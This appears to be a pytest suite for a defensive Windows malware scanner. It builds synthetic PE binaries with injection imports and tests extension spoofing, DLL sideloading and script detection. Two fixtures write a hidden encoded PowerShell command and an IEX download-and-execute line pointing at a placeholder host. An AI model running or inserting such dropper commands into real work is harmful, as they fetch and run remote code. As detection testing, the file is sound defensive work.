"""Unit and integration tests for Step 1: Windows File & Artifact Inspector."""

from __future__ import annotations

import os
import struct
from pathlib import Path

from file_inspector.analyzers.pe_analyzer import analyze_pe
from file_inspector.analyzers.sideload_analyzer import flag_dll_sideloading
from file_inspector.core.cache import ScanCache
from file_inspector.core.models import ScanResult, SignatureStatus, Verdict
from file_inspector.detection.scorer import inspect_file
from file_inspector.discovery.walker import scan_directories
from scan_all import run_all_high_risk_scan


def _build_synthetic_pe64(
    rwx: bool = True,
    high_entropy_payload: bool = True,
    imported_apis: tuple[str, ...] = ("VirtualAllocEx", "WriteProcessMemory"),
) -> bytes:
    """Construct a minimal valid PE32+ binary in memory for safe static parser testing."""
    # Layout:
    # 0x000..0x040: DOS header (e_lfanew = 0x80)
    # 0x080..0x198: PE\0\0 + COFF(20) + Opt64(240) + 1 SectionHeader(40)
    # 0x200..0x400: .text / payload section (RVA 0x1000)
    # 0x400..0x800: .idata section (RVA 0x2000)
    e_lfanew = 0x80
    coff_size = 20
    opt_size = 240  # Standard PE32+ optional header with 16 data directories
    sec_count = 2

    buf = bytearray(0x800)
    buf[0:2] = b"MZ"
    struct.pack_into("<I", buf, 0x3C, e_lfanew)
    buf[e_lfanew : e_lfanew + 4] = b"PE\x00\x00"

    coff_off = e_lfanew + 4
    struct.pack_into("<HHIIIHH", buf, coff_off, 0x8664, sec_count, 0x65000000, 0, 0, opt_size, 0x0022)

    opt_off = coff_off + coff_size
    struct.pack_into("<H", buf, opt_off, 0x20B)  # PE32+
    struct.pack_into("<I", buf, opt_off + 108, 16)  # NumberOfRvaAndSizes
    # DataDirectory[1] = Import Table at opt_off + 112 + 8 -> RVA 0x2000, size 40
    struct.pack_into("<II", buf, opt_off + 112 + 8, 0x2000, 40)

    sec_off = opt_off + opt_size
    text_chars = 0x20000000 | 0x40000000 | (0x80000000 if rwx else 0)
    struct.pack_into(
        "<8sIIIIIIHHI",
        buf,
        sec_off,
        b".text\x00\x00\x00",
        0x200,
        0x1000,
        0x200,
        0x200,
        0,
        0,
        0,
        0,
        text_chars,
    )
    struct.pack_into(
        "<8sIIIIIIHHI",
        buf,
        sec_off + 40,
        b".idata\x00\x00",
        0x400,
        0x2000,
        0x400,
        0x400,
        0,
        0,
        0,
        0,
        0x40000040,
    )

    # Populate .text (0x200..0x400)
    if high_entropy_payload:
        # Uniform pseudo-random byte distribution via deterministic LCG (entropy ~8.0)
        x = 1337
        for i in range(0x200, 0x400):
            x = (1664525 * x + 1013904223) & 0xFFFFFFFF
            buf[i] = (x >> 16) & 0xFF
    else:
        buf[0x200:0x400] = b"\x90" * 0x200

    # Populate .idata at offset 0x400 (RVA 0x2000):
    # 0x400..0x428: IMAGE_IMPORT_DESCRIPTOR[0] (20B) + zero terminator (20B)
    # 0x430..: ILT (8-byte entries + null)
    # 0x460..: DLL name "KERNEL32.dll\0"
    # 0x480..: Hint/Name entries
    ilt_rva = 0x2030
    dll_name_rva = 0x2060
    struct.pack_into("<IIIII", buf, 0x400, ilt_rva, 0, 0, dll_name_rva, ilt_rva)
    dll_bytes = b"KERNEL32.dll\x00"
    buf[0x460 : 0x460 + len(dll_bytes)] = dll_bytes

    hint_cursor = 0x480
    for idx, api in enumerate(imported_apis):
        hint_rva = 0x2000 + (hint_cursor - 0x400)
        struct.pack_into("<Q", buf, 0x430 + idx * 8, hint_rva)
        struct.pack_into("<H", buf, hint_cursor, idx)
        encoded = api.encode("ascii") + b"\x00"
        buf[hint_cursor + 2 : hint_cursor + 2 + len(encoded)] = encoded
        hint_cursor += 2 + len(encoded)

    return bytes(buf)


def test_clean_powershell_script(tmp_path: Path) -> None:
    ps = tmp_path / "hello.ps1"
    ps.write_text('Write-Output "Hello, system check complete."\nGet-Date\n', encoding="utf-8")

    result = inspect_file(ps, verify_sig=False)
    assert result.verdict == Verdict.CLEAN
    assert result.risk_score < 30
    assert result.script_info is not None
    assert result.script_info.matched_indicators == []


def test_suspicious_obfuscated_script(tmp_path: Path) -> None:
    fake_b64 = "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQQ=="
    ps = tmp_path / "dropper_sim.ps1"
    ps.write_text(
        f"powershell -WindowStyle Hidden -EncodedCommand {fake_b64}\n"
        f"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/stage')\n",
        encoding="utf-8",
    )

    result = inspect_file(ps, verify_sig=False)
    assert result.verdict == Verdict.MALICIOUS
    assert result.risk_score >= 65
    rule_ids = {f.rule_id for f in result.findings}
    assert "SCRIPT_SUSPICIOUS_INDICATORS" in rule_ids
    assert "SCRIPT_BASE64_PAYLOAD" in rule_ids


def test_synthetic_pe64_rwx_high_entropy_and_imports(tmp_path: Path) -> None:
    pe_bytes = _build_synthetic_pe64(
        rwx=True,
        high_entropy_payload=True,
        imported_apis=("VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"),
    )
    exe = tmp_path / "synthetic_sample.exe"
    exe.write_bytes(pe_bytes)

    pe_info = analyze_pe(exe)
    assert pe_info is not None
    assert pe_info.is_64bit is True
    assert pe_info.rwx_sections == [".text"]
    assert pe_info.max_section_entropy >= 7.0
    assert "KERNEL32.dll" in pe_info.imported_dlls
    assert set(pe_info.suspicious_imports["injection_memory"]) == {
        "CreateRemoteThread",
        "VirtualAllocEx",
        "WriteProcessMemory",
    }

    result = inspect_file(exe, verify_sig=True)
    assert result.signature_status == SignatureStatus.UNSIGNED
    assert result.verdict == Verdict.MALICIOUS
    assert result.risk_score >= 65


def test_extension_spoofing_detection(tmp_path: Path) -> None:
    pe_bytes = _build_synthetic_pe64(rwx=False, high_entropy_payload=False, imported_apis=())
    disguised = tmp_path / "invoice.txt"
    disguised.write_bytes(pe_bytes)

    result = inspect_file(disguised, verify_sig=False)
    rule_ids = {f.rule_id for f in result.findings}
    assert "PE_EXTENSION_MISMATCH" in rule_ids
    assert result.verdict in (Verdict.SUSPICIOUS, Verdict.MALICIOUS)


def test_dll_sideloading_flag_and_idempotency(tmp_path: Path) -> None:
    signed_exe = ScanResult(
        path=str(tmp_path / "LegitApp.exe"),
        size_bytes=1024,
        sha256="a" * 64,
        extension=".exe",
        is_pe_magic=True,
        overall_entropy=5.0,
        signature_status=SignatureStatus.VALID,
        risk_score=0,
        verdict=Verdict.CLEAN,
    )
    unsigned_dll = ScanResult(
        path=str(tmp_path / "version.dll"),
        size_bytes=1024,
        sha256="b" * 64,
        extension=".dll",
        is_pe_magic=True,
        overall_entropy=5.5,
        signature_status=SignatureStatus.UNSIGNED,
        risk_score=15,
        verdict=Verdict.CLEAN,
    )

    flag_dll_sideloading([signed_exe, unsigned_dll])
    flag_dll_sideloading([signed_exe, unsigned_dll])  # Verify idempotency

    sideload_findings = [f for f in unsigned_dll.findings if f.rule_id == "DLL_SIDELOAD_RISK"]
    assert len(sideload_findings) == 1
    assert unsigned_dll.risk_score == 40
    assert unsigned_dll.verdict == Verdict.SUSPICIOUS


def test_scan_cache_and_directory_walker(tmp_path: Path) -> None:
    script = tmp_path / "helper.bat"
    script.write_text("@echo off\necho ok\n", encoding="utf-8")
    cache_path = tmp_path / "cache.json"

    cache = ScanCache(cache_path)
    first_results = scan_directories([tmp_path], cache=cache, verify_sig=False)
    assert len(first_results) == 1
    assert cache_path.exists()

    # Re-scan using loaded cache
    cache2 = ScanCache(cache_path)
    st = script.stat()
    cached = cache2.get(str(script.resolve()), st.st_size, st.st_mtime_ns)
    assert cached is not None
    assert cached.sha256 == first_results[0].sha256


def test_real_windows_signed_binary_notepad() -> None:
    notepad = Path(r"C:\Windows\System32\notepad.exe")
    if not notepad.exists():
        return
    result = inspect_file(notepad, verify_sig=True)
    assert result.signature_status == SignatureStatus.VALID
    assert result.signer_subject is not None
    assert result.verdict == Verdict.CLEAN


def test_run_all_high_risk_scan_multiple_nested_dirs_and_workers(tmp_path: Path) -> None:
    from io import StringIO
    from rich.console import Console

    appdata = tmp_path / "AppData"
    temp_nested = appdata / "Local" / "Temp"
    downloads = tmp_path / "Downloads"
    temp_nested.mkdir(parents=True)
    downloads.mkdir(parents=True)

    (appdata / "ok.ps1").write_text("Write-Output 'ok'\n", encoding="utf-8")
    (temp_nested / "evil.ps1").write_text(
        "powershell -WindowStyle Hidden -EncodedCommand "
        + "QUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQUFBQQ==\n"
        + "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')\n",
        encoding="utf-8",
    )
    (downloads / "disguised.txt").write_bytes(
        _build_synthetic_pe64(rwx=False, high_entropy_payload=False, imported_apis=())
    )
    # Note: disguised.txt has .txt extension, so default extension scan skips .txt;
    # test an .exe in Downloads too.
    (downloads / "dropper.exe").write_bytes(
        _build_synthetic_pe64(
            rwx=True,
            high_entropy_payload=True,
            imported_apis=("VirtualAllocEx", "WriteProcessMemory"),
        )
    )

    out_json = tmp_path / "out" / "combined.json"
    buf = StringIO()
    results = run_all_high_risk_scan(
        target_dirs=[appdata, temp_nested, downloads],
        workers=4,
        verify_sig=False,
        use_cache=False,
        output_json=out_json,
        console=Console(file=buf, force_terminal=False),
    )

    # Nested temp_nested inside appdata must not duplicate evil.ps1
    paths = [Path(r.path) for r in results]
    assert len(results) == 3
    assert len(set(paths)) == 3
    assert out_json.exists()
    verdicts = {Path(r.path).name: r.verdict for r in results}
    assert verdicts["ok.ps1"] == Verdict.CLEAN
    assert verdicts["evil.ps1"] == Verdict.MALICIOUS
    assert verdicts["dropper.exe"] == Verdict.MALICIOUS
